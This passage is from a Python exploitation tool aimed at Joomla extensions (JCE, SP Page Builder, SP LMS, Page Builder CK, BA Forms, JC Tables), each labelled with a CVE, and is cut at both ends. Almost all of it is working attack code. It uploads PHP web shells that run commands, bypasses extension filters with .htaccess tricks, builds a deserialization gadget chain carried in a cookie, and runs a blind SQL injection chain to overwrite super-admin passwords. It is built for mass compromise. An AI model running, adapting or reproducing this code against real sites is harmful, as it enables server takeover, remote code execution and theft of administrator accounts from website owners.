                    (SHELL_ALFA,               "text/plain"),
                    (JCE_SHELL,                "image/gif"),
                    (b"GIF89a\n" + SHELL_ALFA, "image/gif"),
                ]:
                    if jce_rpc_upload(session, base, token, f"{sn2}.php", data, ct):
                        time.sleep(0.5)
                        origin = re.match(r'https?://[^/]+', base).group(0)
                        su = f"{origin}/images/{sn2}.php"
                        if _jce_verify_shell(session, su):
                            return True, su
    except requests.exceptions.ConnectionError:
        if verbose:
            sprint(f"{R}[-] Connection refused: {target}{W}")
    except requests.exceptions.Timeout:
        if verbose:
            sprint(f"{R}[-] Timeout: {target}{W}")
    except requests.exceptions.RequestException as e:
        if verbose:
            sprint(f"{R}[-] Request error: {e}{W}")
    except RuntimeError as e:
        if verbose:
            sprint(f"{R}[-] {e}{W}")
    return False, None


# ══════════════════════════════════════════════════════════════════════════════
# MODULE: SPPB  (CVE-2026-48908)
# ══════════════════════════════════════════════════════════════════════════════

SPPB_TASK     = "index.php?option=com_sppagebuilder&task=asset.uploadCustomIcon"
SPPB_ICONBASE = "media/com_sppagebuilder/assets/iconfont"
SPPB_HTACCESS = b"AddType application/x-httpd-php .PHP\n"
SPPB_HTACCESS_ALT = b"AddType application/x-httpd-php .php\nAddType application/x-httpd-php .PHP\n"


def _sppb_verify_rce(sess, base, shell_path, token):
    """SPPB shell takes ?t=<token>&c=<cmd>; require the computed product."""
    a, b, expect = _arith()
    tag = "P" + uuid.uuid4().hex[:10]
    want = "%s_%s" % (tag, expect)
    try:
        r = sess.get('%s/%s' % (base, shell_path),
                     params={'t': token, 'c': 'echo %s_$((%d*%d))' % (tag, a, b)},
                     verify=False, timeout=_TIMEOUT)
    except Exception:
        return False
    if r.status_code != 200 or _jce_is_html_page(r.text):
        return False
    return want in (r.text or "")[:4000]


def _sppb_verify_alfa(sess, base, shell_path):
    try:
        r = sess.get('%s/%s' % (base, shell_path), verify=False, timeout=_TIMEOUT)
    except Exception:
        return False
    if r.status_code != 200 or _jce_is_html_page(r.text):
        return False
    body = r.text
    if len(body.strip()) < 16:
        return False
    return any(m in body.lower() for m in (
        'filesman', 'tiny file manager', 'uname:', 'alfa shell', 'cmd.php',
    ))


def sppb_build_zip(name, shell_rel, token, extra_files, payload=None):
    if payload is None:
        shell = ('<?php if(($_GET["t"]??"")==="%s"){@system($_GET["c"]??"id");} '
                 'else {http_response_code(404);} ?>' % token).encode()
    else:
        shell = payload
    selection = json.dumps({
        "IcoMoonType": "selection", "icons": [],
        "metadata": {"name": name},
        "preferences": {"fontPref": {"prefix": "ico-", "metadata": {"fontFamily": name}}},
    }).encode()
    buf = io.BytesIO()
    z = zipfile.ZipFile(buf, 'w', zipfile.ZIP_DEFLATED)
    z.writestr('selection.json', selection)
    z.writestr('style.css', b'.ico-x:before{content:"x";}')
    z.writestr('fonts/%s.ttf' % name, b'FONT')
    for path, data in extra_files.items():
        z.writestr(path, data)
    z.writestr(shell_rel, shell)
    z.close()
    return buf.getvalue()

def sppb_upload(sess, base, zip_bytes, name):
    files = {'custom_icon': ('%s.zip' % name, zip_bytes, 'application/zip')}
    try:
        r = sess.post('%s/%s' % (base, SPPB_TASK), files=files, verify=False, timeout=_TIMEOUT)
    except requests.RequestException:
        return None
    if 'You require admin access' in r.text:
        return 'PATCHED'
    try:
        data = r.json()
    except ValueError:
        return None
    if not data.get('status'):
        return None
    css = data.get('data', {}).get('css_path', '')
    return css.rsplit('/', 1)[0] if css else '%s/%s' % (SPPB_ICONBASE, name)

def sppb_run(sess, base, shell_path, token, cmd):
    r = sess.get('%s/%s' % (base, shell_path),
                 params={'t': token, 'c': cmd}, verify=False, timeout=_TIMEOUT)
    return r.status_code, r.text

def sppb_try_methods(sess, base, token, payload=None):
    methods = [
        ('plain .php',       'php', {}),
        ('.PHP + .htaccess', 'PHP', {'fonts/.htaccess': SPPB_HTACCESS}),
        ('.php + alt htaccess', 'php', {'fonts/.htaccess': SPPB_HTACCESS_ALT}),
        ('.phtml',           'phtml', {}),
    ]
    for label, ext, extra in methods:
        name, shell = 'ico' + rnd(6), 'f' + rnd(6)
        shell_rel    = 'fonts/%s.%s' % (shell, ext)
        zip_bytes    = sppb_build_zip(name, shell_rel, token, extra, payload=payload)
        iconfont_dir = sppb_upload(sess, base, zip_bytes, name)
        if iconfont_dir == 'PATCHED':
            return 'PATCHED', None, None
        if not iconfont_dir:
            continue
        shell_path = '%s/fonts/%s.%s' % (iconfont_dir, shell, ext)
        if payload is None:
            if _sppb_verify_rce(sess, base, shell_path, token):
                return iconfont_dir, shell_path, label
        elif _sppb_verify_alfa(sess, base, shell_path):
            return iconfont_dir, shell_path, label
    return None, None, None

def exploit_sppb(base, proxy=None, verbose=True, use_alfa=False):
    sess = requests.Session()
    sess.headers['User-Agent'] = UA
    if proxy:
        sess.proxies = {"http": proxy, "https": proxy}
    origin = re.match(r'(https?://[^/]+)', base)
    origin = origin.group(1).rstrip('/') if origin else None
    targets = [base] if (not origin or origin == base.rstrip('/')) else [base, origin]
    for tgt in targets:
        token = rnd(16) if not use_alfa else None
        payload = SHELL_ALFA if use_alfa else None
        iconfont_dir, shell_path, method = sppb_try_methods(
            sess, tgt, token, payload=payload)
        if iconfont_dir == 'PATCHED':
            return False, None
        if not iconfont_dir or not shell_path:
            continue
        if use_alfa:
            shell_url = '%s/%s' % (tgt, shell_path)
            tag = 'SPPB-ALFA'
        else:
            shell_url = '%s/%s?t=%s' % (tgt, shell_path, token)
            tag = 'SPPB'
        if verbose:
            sprint(f"{G}[+] [{tag}] {shell_url} ({method}){W}")
        return True, shell_url
    return False, None


# ══════════════════════════════════════════════════════════════════════════════
# MODULE: SPLMS  (CVE-2026-48909)
# ══════════════════════════════════════════════════════════════════════════════

SPLMS_CART_PATH   = "/index.php?option=com_splms&view=cart"
SPLMS_PROBE_SER   = base64.b64encode(b'O:8:"stdClass":0:{}').decode()
SPLMS_PROBE_BEN   = base64.b64encode(b'not_php_serialized_data').decode()
SPLMS_SERVER_ROOTS = ['/var/www/html', '/var/www', '/srv/www/htdocs', '/htdocs']
SPLMS_WRITE_SFXS   = ['/tmp', '/images', '/cache', '/media']


def _splms_s(s):
    return f's:{len(s.encode())}:"{s}";'

def _splms_pk(name):
    return f'\x00*\x00{name}'

def _splms_build_serialized(webshell_path, fmt):
    entry = (
        'O:23:"Joomla\\CMS\\Log\\LogEntry":3:{'
        's:4:"date";s:10:"1234567890";'
        's:4:"time";s:1:"t";'
        's:1:"f";s:3:"xxx";'
        '}'
    )
    cn = 'Joomla\\CMS\\Log\\Logger\\FormattedtextLogger'
    props = (
        _splms_s(_splms_pk('defer'))           + 'b:1;' +
        _splms_s(_splms_pk('options'))         + 'a:1:{s:16:"text_file_no_php";b:1;}' +
        _splms_s(_splms_pk('path'))            + _splms_s(webshell_path) +
        _splms_s(_splms_pk('deferredEntries')) + f'a:1:{{i:0;{entry}}}' +
        _splms_s(_splms_pk('format'))          + _splms_s(fmt) +
        _splms_s(_splms_pk('fields'))          + 'a:0:{}'
    )
    return f'O:{len(cn.encode())}:"{cn}":6:{{{props}}}'

def splms_build_payload(webshell_path, php_code):
    hex_code   = php_code.encode().hex()
    core       = f'<?php fwrite(fopen("{webshell_path}","w"),hex2bin("{hex_code}"));'
    pad_prefix = '/*'
    pad_suffix = '*/;?>'
    PAD_CHARS  = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789'
    for target_fmt_len in range(200, 8000):
        pad_len = target_fmt_len - len(core.encode()) - len(pad_prefix) - len(pad_suffix)
        if pad_len < 0:
            continue
        fmt_probe = core + pad_prefix + PAD_CHARS[0] * pad_len + pad_suffix
        ser_probe = _splms_build_serialized(webshell_path, fmt_probe).encode('latin-1')
        if len(ser_probe) % 3 != 0:
            continue
        for pad_char in PAD_CHARS:
            fmt = core + pad_prefix + pad_char * pad_len + pad_suffix
            b64 = base64.b64encode(
                _splms_build_serialized(webshell_path, fmt).encode('latin-1')
            ).decode()
            if '/' not in b64 and '+' not in b64:
                return b64
    raise RuntimeError("Could not find filter-safe payload")

def splms_detect(sess, base):
    url = base.rstrip('/') + SPLMS_CART_PATH
    try:
        r0 = sess.get(url, timeout=_TIMEOUT, verify=False)
        if r0.status_code == 404 or r0.status_code >= 500:
            return False
        r_ben = sess.get(url, cookies={'lmsOrders': SPLMS_PROBE_BEN}, timeout=_TIMEOUT, verify=False)
        r_prb = sess.get(url, cookies={'lmsOrders': SPLMS_PROBE_SER}, timeout=_TIMEOUT, verify=False)
    except Exception:
        return False
    if r_prb.status_code == 500 and r_ben.status_code == 200:
        return True
    for ind in ['PHP Warning', 'PHP Fatal error', 'TypeError', 'unserialize()']:
        if ind in r_prb.text and ind not in r_ben.text:
            return True
    return False

def splms_leak_root(sess, base):
    b = base.rstrip('/')
    for info_path in ('/phpinfo.php', '/info.php'):
        try:
            r = sess.get(b + info_path, verify=False, timeout=_TIMEOUT)
            if r.status_code != 200 or 'DOCUMENT_ROOT' not in r.text:
                continue
            m = re.search(
                r'DOCUMENT_ROOT[^<]*</td>[^<]*<td[^>]*>\s*([^<\s][^<]*?)\s*</td>', r.text)
            if m:
                root = m.group(1).strip().rstrip('/')
                if len(root) > 3:
                    return root
            m = re.search(
                r'SCRIPT_FILENAME[^<]*</td>[^<]*<td[^>]*>\s*([^<\s][^<]*?)\s*</td>', r.text)
            if m:
                root = re.sub(r'/[^/]+\.php$', '', m.group(1).strip()).rstrip('/')
                if len(root) > 3:
                    return root
        except Exception:
            pass
    try:
        r = sess.get(b + '/administrator/', verify=False, timeout=_TIMEOUT)
        m = re.search(r'/home\d*/([^/"<\s]+)/public_html', r.text)
        if m:
            return f'/home/{m.group(1)}/public_html'
    except Exception:
        pass
    return None

def splms_try_write(sess, base, server_path, url_suffix, fname, php_code):
    cart_url  = base.rstrip('/') + SPLMS_CART_PATH
    shell_url = base.rstrip('/') + f'{url_suffix}/{fname}.php'
    try:
        payload = splms_build_payload(server_path, php_code)
    except RuntimeError:
        return None
    try:
        sess.get(cart_url, cookies={'lmsOrders': payload}, timeout=_TIMEOUT, verify=False)
    except Exception:
        return None
    time.sleep(0.8)
    try:
        r = sess.get(shell_url, timeout=_TIMEOUT, verify=False)
        if r.status_code == 200:
            return shell_url
    except Exception:
        pass
    return None

def splms_try_exploit(sess, base, php_code):
    fname  = 'sp' + rnd(6)
    leaked = splms_leak_root(sess, base)
    roots  = ([leaked] if leaked else []) + list(SPLMS_SERVER_ROOTS)
    for root in roots:
        for suffix in SPLMS_WRITE_SFXS:
            result = splms_try_write(
                sess, base, f'{root}{suffix}/{fname}.php', suffix, fname, php_code)
            if result:
                return result
    return None

def exploit_splms(base, proxy=None):
    sess = requests.Session()
    sess.headers['User-Agent'] = UA
    if proxy:
        sess.proxies = {"http": proxy, "https": proxy}
    origin = re.match(r'(https?://[^/]+)', base)
    origin = origin.group(1).rstrip('/') if origin else None
    targets = [base] if (not origin or origin == base.rstrip('/')) else [base, origin]
    for tgt in targets:
        if not splms_detect(sess, tgt):
            continue
        shell_url = splms_try_exploit(sess, tgt, SHELL_ALFA.decode())
        return True, shell_url
    return False, None


# ══════════════════════════════════════════════════════════════════════════════
# MODULE: PBCK  (CVE-2026-56290 — browse.ajaxAddPicture file upload → RCE)
# ══════════════════════════════════════════════════════════════════════════════

_PBCK_ENDPOINT_TIMEOUT = 15

_PBCK_TASKS = [
    "browse.ajaxAddPicture",
    "ajax.upload", "ajax.uploadFile", "file.upload", "upload.file", "image.upload",
    "ajax.uploadfile", "media.upload", "upload.ajax", "files.upload", "upload",
]

_PBCK_FILE_PARAMS = ["file", "Filedata", "image", "upload"]

_PBCK_FOLDER_PARAMS = ["path", "folder", "dir", "upload_path", "uploadfolder"]

_PBCK_DEST_PATHS = [
    "media/com_pagebuilderck/gfonts/",
    "media/com_pagebuilderck/",
    "media/com_pagebuilderck/fonts/",
    "media/com_pagebuilderck/css/",
    "media/com_pagebuilderck/js/",
    "media/com_pagebuilderck/assets/",
    "media/com_pagebuilderck/images/",
    "media/", "images/", "images/stories/", "tmp/", "cache/",
    "../tmp/", "../media/",
]

_PBCK_SHELL_EXT = [
    "php", "PHP", "pht", "phar", "Php", "pHp", "PhP", "phtml", "phtm",
    "php5", "php7", "PHP5", "PHP7", "pHtml", "php.jpg", "jpg.php",
]

_PBCK_CSRF_PAGES = [
    "",
    "/index.php?option=com_users&view=login",
    "/index.php?option=com_users&view=registration",
    "/administrator/index.php",
]

_PBCK_PROBE_PATHS = [
    "/media/com_pagebuilderck/css/pagebuilderck.css",
    "/media/com_pagebuilderck/js/pagebuilderck.js",
    "/components/com_pagebuilderck/assets/pagebuilderck.js",
    "/administrator/manifests/files/com_pagebuilderck.xml",
]


def _pbck_token(n=12):
    return hashlib.sha256(uuid.uuid4().bytes).hexdigest()[:n]


def _pbck_vuln_version(ver):
    if not ver:
        return True
    try:
        parts = [int(x) for x in ver.split(".")]
        while len(parts) < 3:
            parts.append(0)
        mj, mn, pt = parts[0], parts[1], parts[2]
        if mj != 3:
            return mj < 3
        if mn <= 1 and pt <= 1:
            return True
        if mn <= 4 and pt <= 10:
            return True
        if mn <= 5 and pt <= 10:
            return True
        return False
    except (ValueError, IndexError):
        return True


def pbck_detect_component(session, base):
    """Return (found, version_or_none)."""
    base = base.rstrip("/")
    version = None
    try:
        r = session.get(base, verify=False, timeout=_TIMEOUT)
        html = r.text.lower()
    except Exception:
        html = ""

    strong = ("com_pagebuilderck", "/pagebuilderck/", "/media/com_pagebuilderck")
    found = any(k in html for k in strong)
    if "pagebuilderck" in html:
        found = found or any(c in html for c in (
            "pbck_", "pagebuilderck.css", "pagebuilderck.js",
        ))

    if html:
        for pat in (
            r'pagebuilderck[/"][^vV]*[vV]?(\d+\.\d+\.\d+)',
            r'pagebuilder[_]?ck[^0-9]*(\d+\.\d+\.\d+)',
        ):
            m = re.search(pat, html, re.I)
            if m:
                version = m.group(1)
                break

    for probe in _PBCK_PROBE_PATHS:
        try:
            rp = session.head(base + probe, verify=False, timeout=_TIMEOUT, allow_redirects=False)
            if rp.status_code == 200:
                found = True
                if "manifest" in probe and not version:
                    try:
                        rx = session.get(base + probe, verify=False, timeout=_TIMEOUT)
                        m = re.search(r'<version>([\d.]+)</version>', rx.text)
                        if m:
                            version = m.group(1)
                    except Exception:
                        pass
                break
        except Exception:
            continue

    return found, version


def pbck_harvest_csrf(session, base):
    """Return (token_name, '1') or None."""
    base = base.rstrip("/")
    for page in _PBCK_CSRF_PAGES:
        url = base + page if page else base
        try:
            r = session.get(url, verify=False, timeout=_TIMEOUT)
        except Exception:
            continue
        html = r.text
        m = re.search(
            r'<input[^>]+type=["\']hidden["\'][^>]+name=["\']([a-f0-9]{32})["\'][^>]+value=["\']1["\']',
            html,
        )
        if m:
            return m.group(1), "1"
        m = re.search(r'["\']csrf\.token["\']\s*:\s*["\']([a-f0-9]{32})["\']', html)
        if m:
            return m.group(1), "1"
        token = _jce_find_token(html)
        if token:
            return token, "1"
    return None


def _pbck_discover_endpoint(session, base, csrf_name, verbose=False):
    tag = _pbck_token(8)
    probe_name = f"pbck_p_{tag}.txt"
    probe_data = f"PBCK_PROBE_{tag}".encode()

    t1_tasks = ["browse.ajaxAddPicture", "ajax.upload", "ajax.uploadFile", "file.upload"]
    t1_files = ["file", "Filedata"]
    t1_folders = ["path", "folder", "dir"]
    t1_dests = _PBCK_DEST_PATHS[:4]

    t1 = [(t, fn, fpn, dp) for t in t1_tasks for fn in t1_files
          for fpn in t1_folders for dp in t1_dests]
    t2 = [(t, fn, fpn, dp) for t in _PBCK_TASKS for fn in _PBCK_FILE_PARAMS
          for fpn in _PBCK_FOLDER_PARAMS for dp in _PBCK_DEST_PATHS
          if (t, fn, fpn, dp) not in t1]

    deadline = time.time() + _PBCK_ENDPOINT_TIMEOUT
    for task, file_param, folder_param, dest_path in t1 + t2:
        if time.time() > deadline:
            break
        upload_url = (
            f"{base}/index.php?option=com_pagebuilderck"
            f"&task={task}&{csrf_name}=1"
        )
        try:
            r = session.post(
                upload_url,
                files={file_param: (probe_name, probe_data, "text/plain")},
                data={folder_param: dest_path},
                verify=False, timeout=_TIMEOUT,
            )
        except Exception:
            continue
        if r.status_code not in (200, 201, 303):
            continue
        probe_url = urljoin(base + "/", dest_path + probe_name)
        try:
            r2 = session.get(probe_url, verify=False, timeout=_TIMEOUT)
        except Exception:
            continue
        if r2.status_code == 200 and f"PBCK_PROBE_{tag}" in r2.text:
            if verbose:
                sprint(f"{G}[+] PBCK endpoint: task={task} file={file_param} {folder_param}={dest_path}{W}")
            return {
                "task": task,
                "file_param": file_param,
                "folder_param": folder_param,
                "dest_folder": dest_path,
            }
    return None


def _pbck_deploy_shell(session, base, endpoint, csrf_name, verbose=False):
    shell_id = _pbck_token(8)
    rce_marker = _pbck_token(16)
    shell_code = (
        f"<html><body><form method=post enctype=multipart/form-data>"
        f"<input type=file name=f><input type=submit value=Upload></form><pre><?php\n"
        f"if(isset($_FILES['f'])){{move_uploaded_file($_FILES['f']['tmp_name'],"
        f"$_FILES['f']['name']);echo $_FILES['f']['name'].' OK';}}\n"
        f"if(isset($_GET['c'])){{echo $((int)0+1)?'':'X';@system($_GET['c']);}}\n"
        f"if(isset($_GET['cleanup'])){{@unlink(__FILE__);die('CLEANED');}}\n"
        f"echo '{rce_marker}';\n?></pre></body></html>"
    ).encode()

    task = endpoint["task"]
    file_param = endpoint["file_param"]
    folder_param = endpoint["folder_param"]
    upload_url = f"{base}/index.php?option=com_pagebuilderck&task={task}&{csrf_name}=1"
    dest_first = endpoint["dest_folder"]
    paths = [dest_first] + [d for d in _PBCK_DEST_PATHS if d != dest_first][:7]

    for dest in paths:
        for ext in _PBCK_SHELL_EXT:
            shell_name = f"pbck_{shell_id}.{ext}"
            try:
                r = session.post(
                    upload_url,
                    files={file_param: (shell_name, shell_code, "application/x-php")},
                    data={folder_param: dest},
                    verify=False, timeout=_TIMEOUT,
                )
            except Exception:
                continue
            if r.status_code not in (200, 201, 303):
                continue
            shell_url = urljoin(base + "/", dest + shell_name)
            if _rce_proof(session, shell_url, rce_marker):
                if verbose:
                    sprint(f"{G}[+] PBCK RCE confirmed: {shell_url}{W}")
                return shell_url
            try:
                r2 = session.get(shell_url, verify=False, timeout=_TIMEOUT)
                body = r2.text.strip()
            except Exception:
                continue
            if body and "Not Found" not in body and "404" not in body:
                try:
                    session.get(f"{shell_url}?cleanup=1", verify=False, timeout=_TIMEOUT)
                except Exception:
                    pass
    return None


def _pbck_exploit_one(session, base, verbose=False):
    found, version = pbck_detect_component(session, base)
    if not found:
        return False, None, "no_component"
    if version and not _pbck_vuln_version(version):
        if verbose:
            sprint(f"{Y}[~] PBCK patched (v{version}){W}")
        return False, None, "patched"

    csrf = pbck_harvest_csrf(session, base)
    if not csrf:
        return False, None, "no_csrf"

    csrf_name, _ = csrf
    if verbose:
        ver_s = f" v{version}" if version else ""
        sprint(f"{G}[+] Page Builder CK detected{ver_s}{W}")

    endpoint = _pbck_discover_endpoint(session, base, csrf_name, verbose=verbose)
    if not endpoint:
        return False, None, "no_endpoint"

    shell_url = _pbck_deploy_shell(session, base, endpoint, csrf_name, verbose=verbose)
    if shell_url:
        return True, shell_url, "rce"
    return False, None, "upload_failed"


def pbck_exploit(base, proxy=None, verbose=True):
    """
    CVE-2026-56290 — unauthenticated file upload via browse.ajaxAddPicture → RCE.
    Returns: (success, shell_url)
    """
    sess = requests.Session()
    sess.headers["User-Agent"] = UA
    if proxy:
        sess.proxies = {"http": proxy, "https": proxy}

    base = base.rstrip("/")
    origin_m = re.match(r"(https?://[^/]+)", base)
    origin = origin_m.group(1).rstrip("/") if origin_m else None
    targets = [base] if (not origin or origin == base) else [base, origin]

    for tgt in targets:
        try:
            ok, shell, reason = _pbck_exploit_one(sess, tgt, verbose=verbose)
            if ok and shell:
                return True, shell
            if reason == "patched":
                return False, None
        except Exception as e:
            if verbose:
                sprint(f"{R}[-] PBCK error: {str(e)[:60]}{W}")
    return False, None


# ══════════════════════════════════════════════════════════════════════════════
# MODULE: BAFORMS  (CVE-2026-56291 — com_baforms upload tanpa auth -> RCE)
# ══════════════════════════════════════════════════════════════════════════════
# Endpoint : index.php?option=com_baforms&task=form.uploadAttachmentFile
# Bug      : tidak ada cek ekstensi maupun permission; nama file disusun
#            "$name.$ext" dari input user, lalu jatuh ke
#            images/baforms/uploads/form-{id}/ yang bisa dieksekusi PHP.
# Terdampak: com_baforms < 2.4.1
# Cek versi: administrator/components/com_baforms/baforms.xml

_BAF_UPLOAD_TASK = "form.uploadAttachmentFile"

_BAF_PROBE_PATHS = [
    "/administrator/components/com_baforms/baforms.xml",
    "/components/com_baforms/baforms.php",
    "/media/com_baforms/css/baforms.css",
    "/images/baforms/",
]

_BAF_UPLOAD_DIRS = [
    "images/baforms/uploads/form-1/",
    "images/baforms/uploads/",
    "images/baforms/",
    "images/",
    "tmp/",
]


def _baf_version_vuln(ver):
    """True kalau < 2.4.1 (atau versi tidak terbaca)."""
    if not ver:
        return True
    try:
        p = [int(x) for x in re.findall(r"\d+", ver)[:3]]
        while len(p) < 3:
            p.append(0)
        return (p[0], p[1], p[2]) < (2, 4, 1)
    except (ValueError, IndexError):
        return True


def baf_detect(session, base, verbose=False):
    """Deteksi komponen & versi. Return (found, version, evidence)."""
    base = base.rstrip("/")
    version = None
    evidence = None
    for path in _BAF_PROBE_PATHS:
        try:
            r = session.get(base + path, verify=False, timeout=_TIMEOUT,
                            allow_redirects=False)
        except Exception:
            continue
        if r.status_code not in (200, 403):
            continue
        text = r.text[:20000]
        if path.endswith(".xml"):
            m = re.search(r"<version>\s*([\d.]+)\s*</version>", text, re.I)
            if m:
                version = m.group(1)
                evidence = path
                break
        # komponen hidup kalau ada jejak namanya di body
        if "baforms" in text.lower() and path != "/images/baforms/":
            evidence = evidence or path
    return bool(evidence), version, evidence


def baf_token(n=10):
    return rnd(n)


def baf_upload(session, base, filename, payload, verbose=False):
    """Kirim file ke endpoint upload. Return (ok, resp_text, status)."""
    base = base.rstrip("/")
    url = f"{base}/index.php?option=com_baforms&task={_BAF_UPLOAD_TASK}"
    # Endpoint menerima multipart; nama file dipakai apa adanya oleh bug,
    # jadi ekstensi bahaya bisa langsung dipakai.
    files = {
        "file": (filename, payload, "application/octet-stream"),
        "attachment": (filename, payload, "application/octet-stream"),
    }
    data = {"form_id": "1", "item_id": "1", "field_id": "1"}
    for key in ("file", "attachment"):
        single = {key: files[key]}
        try:
            r = session.post(url, files=single, data=data, verify=False,
                             timeout=_TIMEOUT, allow_redirects=True)
        except Exception as e:  # noqa: BLE001
            if verbose:
                sprint(f"{R}[-] BAF upload error: {str(e)[:60]}{W}")
            continue
        body = (r.text or "")[:4000]
        low = body.lower()
        if any(k in low for k in ('"success":true', "uploaded", "success",
                                  "filename", '"path"')):
            return True, body, r.status_code
        if r.status_code in (200, 201) and filename.split(".")[-1] in body:
            return True, body, r.status_code
    return False, "", None


def baf_verify(session, base, candidates, marker, verbose=False):
    """Cari URL yang benar-benar mengeksekusi payload (butuh hasil hitungan)."""
    base = base.rstrip("/")
    for rel in candidates:
        url = base + "/" + rel.lstrip("/")
        if _rce_proof(session, url, marker):
            return True, url
        if verbose:
            try:
                r = session.get(url, verify=False, timeout=_TIMEOUT,
                                allow_redirects=False)
                if r.status_code == 200 and marker in (r.text or "")[:2000]:
                    sprint(f"{Y}[?] {url} disajikan sebagai teks "
                           f"(tidak dieksekusi){W}")
            except Exception:
                pass
    return False, None


def baf_exploit(session, base, verbose=False):
    """Rantai penuh: deteksi -> upload -> cari URL eksekusi.

    Return (ok, shell_url). Payload memakai marker acak supaya hasil positif
    tidak mungkin berasal dari halaman lain.
    """
    base = base.rstrip("/")
    found, version, evidence = baf_detect(session, base, verbose)
    if not found:
        if verbose:
            sprint(f"{Y}[-] BAFORMS tidak terlihat di {base}{W}")
        return False, None
    if not _baf_version_vuln(version):
        if verbose:
            sprint(f"{Y}[-] BAFORMS {version} (patched){W}")
        return False, None
    if verbose:
        sprint(f"{G}[+] BAFORMS terdeteksi v{version or '?'} ({evidence}){W}")

    marker = "BAF" + baf_token(12)
    fname = baf_token(8) + ".php"
    payload = (
        "<?php echo '" + marker + "';"
        "if(function_exists('system')){@system($_GET['c']);}"
        "?>"
    ).encode()

    ok, body, status = baf_upload(session, base, fname, payload, verbose)
    if not ok:
        if verbose:
            sprint(f"{Y}[-] BAF upload tidak diterima (HTTP {status}){W}")
        return False, None

    cands = [d + fname for d in _BAF_UPLOAD_DIRS]
    # kalau respons menyebut path sendiri, dahulukan itu
    m = re.search(r'"?(?:path|file|filename)"?\s*[:=]\s*"?([^"\\,}]+)', body)
    if m:
        cands.insert(0, m.group(1).strip().strip('"'))
    ok, url = baf_verify(session, base, cands, marker, verbose)
    if ok:
        if verbose:
            sprint(f"{G}[+] BAFORMS RCE: {url}?c=id{W}")
        return True, url
    if verbose:
        sprint(f"{Y}[-] BAF upload terkirim tapi URL eksekusi tidak ditemukan{W}")
    return False, None


# ══════════════════════════════════════════════════════════════════════════════
# MODULE: JCTABLES  (CVE-2026-76570 — SQL read/write tanpa auth -> super admin)
# ══════════════════════════════════════════════════════════════════════════════
# Front-end CRUD API com_jctables tidak memeriksa token maupun login:
#   task=getdatarow  -> baca baris tabel APA PUN (nama tabel dari request)
#   task=updatecell  -> tulis kolom APA PUN pada baris APA PUN
# ladb_escape() mengembalikan string apa adanya kalau sudah dibungkus kutip,
# jadi nilai seperti  '' OR (...) OR ''  lolos ke WHERE.
#
# Rantai ke super admin:
#   1. temukan prefix tabel (boolean blind via task=getrow)
#   2. baca <prefix>user_usergroup_map untuk user_id grup 8 (Super Users)
#   3. tulis password hash baru ke <prefix>users
#   4. login /administrator, buat akun super admin tambahan
#
# Terdampak: com_jctables <= 1.10.31.2 (Free), fixed 1.21.1
# Cek versi : administrator/components/com_jctables/jctables.xml

_JCT_BASE = "/index.php?option=com_jctables&format=json"

_JCT_PROBE = [
    "/administrator/components/com_jctables/jctables.xml",
    "/components/com_jctables/jctables.php",
    "/media/com_jctables/css/jctables.css",
]

# password yang kita set sementara; hash dihitung saat runtime kalau php ada
_JCT_TMP_PASS = "Pler2026!x"
# fallback kalau php tidak tersedia (bcrypt cost 12)
_JCT_TMP_HASH = "$2y$12$Wfn5zd2.OCqaOvE/F2PazOrEBgyzaR4wWkKrdkftPu.vGll8HmqqG"


def _jct_version_vuln(ver):
    if not ver:
        return True
    try:
        a = [int(x) for x in re.findall(r"\d+", ver)[:3]]
        while len(a) < 3:
            a.append(0)
        return (a[0], a[1], a[2]) < (1, 21, 1)
    except (ValueError, IndexError):
        return True


def _jct_hash(pw):
    """bcrypt via php kalau ada, kalau tidak pakai hash bawaan."""
    import subprocess
    try:
        out = subprocess.run(
            ["php", "-r", f'echo password_hash("{pw}", PASSWORD_BCRYPT);'],
            capture_output=True, text=True, timeout=10)
        h = out.stdout.strip()
        if h.startswith("$2"):
            return h
    except Exception:
        pass
    return _JCT_TMP_HASH


def jct_detect(session, base, verbose=False):
    base = base.rstrip("/")
    version = None
    found = False
    for path in _JCT_PROBE:
        try:
            r = session.get(base + path, verify=False, timeout=_TIMEOUT,
                            allow_redirects=False)
        except Exception:
            continue
        if r.status_code not in (200, 403):
            continue
        found = True
        if path.endswith(".xml"):
            m = re.search(r"<version>\s*([\d.]+)\s*</version>", r.text, re.I)
            if m:
                version = m.group(1)
                break
    # fallback: endpoint JSON menjawab = komponen hidup
    if not found:
        try:
            r = session.get(f"{base}{_JCT_BASE}&task=getdatarow&tn=x&idx=id&rid=1",
                            verify=False, timeout=_TIMEOUT)
            if r.status_code == 200 and r.text.strip().startswith(("{", "[")):
                found = True
        except Exception:
            pass
    return found, version


def _jct_task(session, base, task, **params):
    base = base.rstrip("/")
    q = {"option": "com_jctables", "format": "json", "task": task}
    q.update(params)
    try:
        r = session.get(base + "/index.php", params=q, verify=False,
                        timeout=_TIMEOUT)
        return r.status_code, r.text
    except Exception as e:  # noqa: BLE001
        return None, str(e)


def jct_read_row(session, base, table, field, value):
    """task=getdatarow — baca satu baris tabel apa pun."""
    st, body = _jct_task(session, base, "getdatarow",
                         tn=table, idx=field, rid=value)
    if st != 200:
        return None
    try:
        j = json.loads(body)
    except ValueError:
        return None
    data = j.get("data")
    if isinstance(data, dict):
        return data
    if isinstance(data, list) and data and isinstance(data[0], dict):
        return data[0]
    return None


def jct_write_cell(session, base, table, field, value, idx_field, rid,
                   mid="4", tid="0"):
    """task=updatecell — tulis satu kolom. Nilai yang sudah dibungkus kutip
    dikembalikan apa adanya oleh ladb_escape, jadi kita bungkus sendiri."""
    val = "'" + str(value).replace("\\", "\\\\").replace("'", "\\'") + "'"
    st, body = _jct_task(session, base, "updatecell",
                         mid=mid, tid=tid, tbl=table, fld=field,
                         val=val, idx=idx_field, rid=rid)
    if st != 200:
        return False, body[:120]
    try:
        j = json.loads(body)
        return (j.get("data", {}).get("status") == "success"), body[:160]
    except ValueError:
        return ("success" in body.lower()), body[:160]


def jct_boolean(session, base, table, cond, mid="4", tid="0"):
    """Satu pertanyaan ya/tidak ke DB lewat task=getrow."""
    idx = "'' OR (" + cond + ") OR ''"
    st, body = _jct_task(session, base, "getrow", tn=table, idx=idx,
                         mid=mid, tid=tid)
    if st != 200:
        return None
    try:
        j = json.loads(body)
    except ValueError:
        return None
    data = j.get("data", {}).get("data")
    return bool(data)


def jct_recover_prefix(session, base, table, verbose=False):
    """Cari prefix tabel lewat panjang nama tabel users."""
    q = ("SELECT LENGTH(table_name) FROM information_schema.tables "
         "WHERE table_schema=database() AND table_name LIKE '%user_usergroup_map' "
         "LIMIT 1")
    lo, hi = 1, 64
    while lo < hi:
        mid = (lo + hi) // 2
